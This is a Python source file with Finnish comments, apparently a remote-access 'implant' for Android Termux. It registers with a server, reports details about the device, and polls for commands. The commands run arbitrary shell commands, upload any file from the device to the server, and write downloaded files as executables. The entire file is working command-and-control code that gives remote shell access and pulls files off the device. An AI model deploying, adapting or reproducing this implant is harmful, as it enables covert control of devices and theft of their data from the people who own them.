"""Tmx implant — vain stdlib, vain ulospäin soittava. Toimii Termuxin python:lla ilman pip:iä.

    python implant.py --url http://host:8080 --key <bootstrap> --label oma-puhelin

Komentoja: shell, get <polku>, put <file-id> <polku>, info, sleep <sek>, exit.
"""

import argparse
import json
import os
import platform
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

MAX_RESULT = 256 * 1024
MAX_FILE = 32 * 1024 * 1024
COMMAND_TIMEOUT = float(os.environ.get("IMPLANT_TIMEOUT", "120"))
POLL_WAIT = 25.0


def http(url: str, token: str = "", data: bytes | None = None,
         headers: dict | None = None, timeout: float = 40) -> tuple[int, bytes]:
    req = urllib.request.Request(url, data=data, method="POST" if data is not None else "GET")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def device_info() -> dict:
    info = {
        "hostname": socket.gethostname(),
        "platform": platform.platform(),
        "python": platform.python_version(),
        "user": os.environ.get("USER") or os.environ.get("LOGNAME") or "?",
        "termux": "com.termux" in os.environ.get("PREFIX", "") or "ANDROID_ROOT" in os.environ,
    }
    for prop in ("ro.product.model", "ro.product.manufacturer", "ro.build.version.release"):
        try:
            out = subprocess.run(
                ["getprop", prop], capture_output=True, timeout=5, text=True
            ).stdout.strip()
        except (OSError, subprocess.SubprocessError):
            out = ""
        if out:
            info[prop.split(".")[-1]] = out
    return info


class Implant:
    def __init__(self, url: str, key: str, label: str, verbose: bool, state_path: str = ""):
        self.url = url.rstrip("/")
        self.key = key
        self.label = label
        self.verbose = verbose
        self.state_path = os.path.expanduser(state_path) if state_path else ""
        self.session = ""
        self.token = ""
        self.running = threading.Event()
        self.running.set()
        self.last_error = ""

    def log(self, message: str) -> None:
        print(f"{time.strftime('%H:%M:%S')} {message}", file=sys.stderr, flush=True)

    def debug(self, message: str) -> None:
        if self.verbose:
            self.log(message)

    def register(self) -> bool:
        body = json.dumps({"label": self.label, "device": device_info()}).encode()
        status, payload = http(
            f"{self.url}/api/register", data=body,
            headers={"Content-Type": "application/json", "X-Bootstrap": self.key},
        )
        if status != 200:
            self.log(f"rekisteröinti epäonnistui: {status} {payload[:120]!r}")
            return False
        data = json.loads(payload)
        self.session, self.token = data["session"], data["token"]
        self.save_state()
        self.log(f"rekisteröity istuntoon {self.session[:8]}")
        return True

    def restore(self) -> bool:
        if not self.state_path or not os.path.isfile(self.state_path):
            return False
        try:
            with open(self.state_path, encoding="utf-8") as handle:
                state = json.load(handle)
        except (OSError, json.JSONDecodeError):
            return False
        if state.get("url") != self.url or not state.get("session"):
            return False
        self.session, self.token = state["session"], state.get("token", "")
        query = urllib.parse.urlencode({"session": self.session})
        try:
            status, _ = http(f"{self.url}/api/ping?{query}", token=self.token, timeout=10)
        except (urllib.error.URLError, OSError):
            return False
        if status != 200:
            self.session = ""
            return False
        self.log(f"jatketaan istuntoa {self.session[:8]}")
        return True

    def save_state(self) -> None:
        if not self.state_path:
            return
        os.makedirs(os.path.dirname(self.state_path) or ".", exist_ok=True)
        tmp = self.state_path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as handle:
            json.dump({"url": self.url, "session": self.session, "token": self.token}, handle)
        os.chmod(tmp, 0o600)
        os.replace(tmp, self.state_path)

    def register_safe(self) -> bool:
        try:
            return self.register()
        except (urllib.error.URLError, OSError, ValueError) as exc:
            self.log(f"rekisteröinti ei onnistunut: {exc}")
            return False

    def run(self) -> int:
        backoff = 2.0
        self.restore()
        while self.running.is_set():
            if not self.session and not self.register_safe():
                if not self.running.wait(backoff):
                    break
                backoff = min(backoff * 2, 60.0)
                continue
            try:
                self.poll_once()
                backoff = 2.0
            except (urllib.error.URLError, OSError, TimeoutError) as exc:
                self.log(f"yhteysvirhe: {exc}")
                if not self.running.wait(backoff):
                    break
                backoff = min(backoff * 2, 60.0)
        return 0

    def poll_once(self) -> None:
        query = urllib.parse.urlencode({"session": self.session})
        status, payload = http(f"{self.url}/api/poll?{query}", token=self.token, timeout=POLL_WAIT + 15)
        if status == 204:
            return
        if status == 401:
            self.log("token hylätty, rekisteröidään uudelleen")
            self.session = ""
            return
        if status != 200:
            raise OSError(f"poll {status}")
        command = json.loads(payload)
        self.debug(f"komento {command['id']}: {command['kind']} {command['arg'] or ''}")
        self.execute(command["id"], command["kind"], command["arg"] or "")

    def execute(self, cmd_id: int, kind: str, arg: str) -> None:
        started = time.time()
        files = []
        status = 0
        stdout = stderr = ""
        truncated = False
        try:
            if kind == "shell":
                status, stdout, stderr, truncated = self.shell(arg)
            elif kind == "get":
                status, stdout, stderr, files = self.send_file(arg)
            elif kind == "put":
                status, stdout, stderr = self.receive_file(arg)
            elif kind == "info":
                stdout = json.dumps(self.info(), indent=2, ensure_ascii=False)
            elif kind == "sleep":
                seconds = float(arg or "5")
                time.sleep(min(seconds, 3600))
                stdout = f"nukuttu {seconds:g} s"
            elif kind == "exit":
                stdout = "sammutetaan"
                self.running.clear()
            else:
                status, stderr = 1, f"tuntematon komento: {kind}"
        except Exception as exc:  # komentovirhe ei saa kaataa implanttia
            status, stderr = 1, f"{type(exc).__name__}: {exc}"
        elapsed = time.time() - started
        self.debug(f"cmd {cmd_id} valmis {elapsed:.2f} s, paluukoodi {status}")
        self.send_result(cmd_id, status, stdout, stderr, truncated, files)

    def shell(self, command: str) -> tuple[int, str, str, bool]:
        try:
            proc = subprocess.run(
                command, shell=True, capture_output=True, timeout=COMMAND_TIMEOUT
            )
        except subprocess.TimeoutExpired:
            return 124, "", f"aikakatkaisu {COMMAND_TIMEOUT:g} s", False
        stdout = proc.stdout.decode("utf-8", "replace")
        stderr = proc.stderr.decode("utf-8", "replace")
        truncated = len(stdout) > MAX_RESULT
        return proc.returncode, stdout[:MAX_RESULT], stderr[:MAX_RESULT], truncated

    def send_file(self, path: str) -> tuple[int, str, str, list]:
        path = os.path.expanduser(path.strip())
        if not os.path.isfile(path):
            return 1, "", f"ei tiedostoa: {path}", []
        size = os.path.getsize(path)
        if size > MAX_FILE:
            return 1, "", f"liian suuri ({size} B > {MAX_FILE} B)", []
        with open(path, "rb") as handle:
            body = handle.read()
        query = urllib.parse.urlencode({"session": self.session, "path": path,
                                        "name": os.path.basename(path)})
        status, payload = http(
            f"{self.url}/api/upload?{query}", token=self.token, data=body,
            headers={"Content-Type": "application/octet-stream"},
        )
        if status != 200:
            return 1, "", f"lataus epäonnistui: {status} {payload[:120]!r}", []
        record = json.loads(payload)
        info = {"id": record["id"], "name": os.path.basename(path), "size": record["size"]}
        return 0, f"lähetetty {info['name']} ({info['size']} B) -> {info['id']}", "", [info]

    def receive_file(self, arg: str) -> tuple[int, str, str]:
        parts = arg.split(maxsplit=1)
        if len(parts) != 2:
            return 1, "", "käyttö: put <file-id> <polku>"
        file_id, target = parts[0], os.path.expanduser(parts[1].strip())
        url = f"{self.url}/api/file/{urllib.parse.quote(file_id)}?{urllib.parse.urlencode({'session': self.session})}"
        status, body = http(url, token=self.token)
        if status != 200:
            return 1, "", f"lataus epäonnistui: {status}"
        os.makedirs(os.path.dirname(os.path.abspath(target)), exist_ok=True)
        with open(target, "wb") as handle:
            handle.write(body)
        os.chmod(target, 0o700)
        return 0, f"kirjoitettu {target} ({len(body)} B)", ""

    def info(self) -> dict:
        facts = device_info()
        facts.update(
            cwd=os.getcwd(),
            disk=dict(zip(("total", "used", "free"), shutil.disk_usage(os.getcwd()))),
            env_prefix=os.environ.get("PREFIX", ""),
            uptime=self.uptime(),
        )
        return facts

    @staticmethod
    def uptime() -> float | None:
        try:
            with open("/proc/uptime") as handle:
                return float(handle.read().split()[0])
        except (OSError, ValueError):
            return None

    def send_result(self, cmd_id: int, status: int, stdout: str, stderr: str,
                    truncated: bool, files: list) -> None:
        body = json.dumps(
            {
                "cmd_id": cmd_id,
                "status": status,
                "stdout": stdout,
                "stderr": stderr,
                "truncated": truncated,
                "files": files,
            }
        ).encode()
        query = urllib.parse.urlencode({"session": self.session})
        for attempt in range(3):
            try:
                status_code, _ = http(
                    f"{self.url}/api/result?{query}", token=self.token, data=body,
                    headers={"Content-Type": "application/json"},
                )
                if status_code == 200:
                    return
                self.log(f"tuloksen lähetys: {status_code}")
            except (urllib.error.URLError, OSError) as exc:
                self.log(f"tuloksen lähetys epäonnistui ({attempt + 1}/3): {exc}")
                time.sleep(2)
        self.log(f"tulos {cmd_id} jäi lähettämättä")


def load_config(path: str) -> dict:
    with open(os.path.expanduser(path), encoding="utf-8") as handle:
        return json.load(handle)


def main() -> int:
    parser = argparse.ArgumentParser(description="Tmx implant")
    parser.add_argument("--config", help="JSON: url, bootstrap, label")
    parser.add_argument("--url")
    parser.add_argument("--key")
    parser.add_argument("--label", default=socket.gethostname())
    parser.add_argument("--state", help="tiedosto istuntotunnukselle (oletus: ei tallennusta)")
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args()

    global POLL_WAIT
    url, key, label = args.url, args.key, args.label
    if args.config:
        config = load_config(args.config)
        url = url or config.get("url")
        key = key or config.get("bootstrap")
        label = config.get("label", label)
        POLL_WAIT = float(config.get("poll_wait", POLL_WAIT))
    if not url or not key:
        parser.error("tarvitaan --url ja --key (tai --config)")

    implant = Implant(url, key, label, args.verbose, args.state or "")
    implant.log(f"käynnistetty, kohde {url}, nimi {label}")
    try:
        return implant.run()
    except KeyboardInterrupt:
        return 0


if __name__ == "__main__":
    raise SystemExit(main())
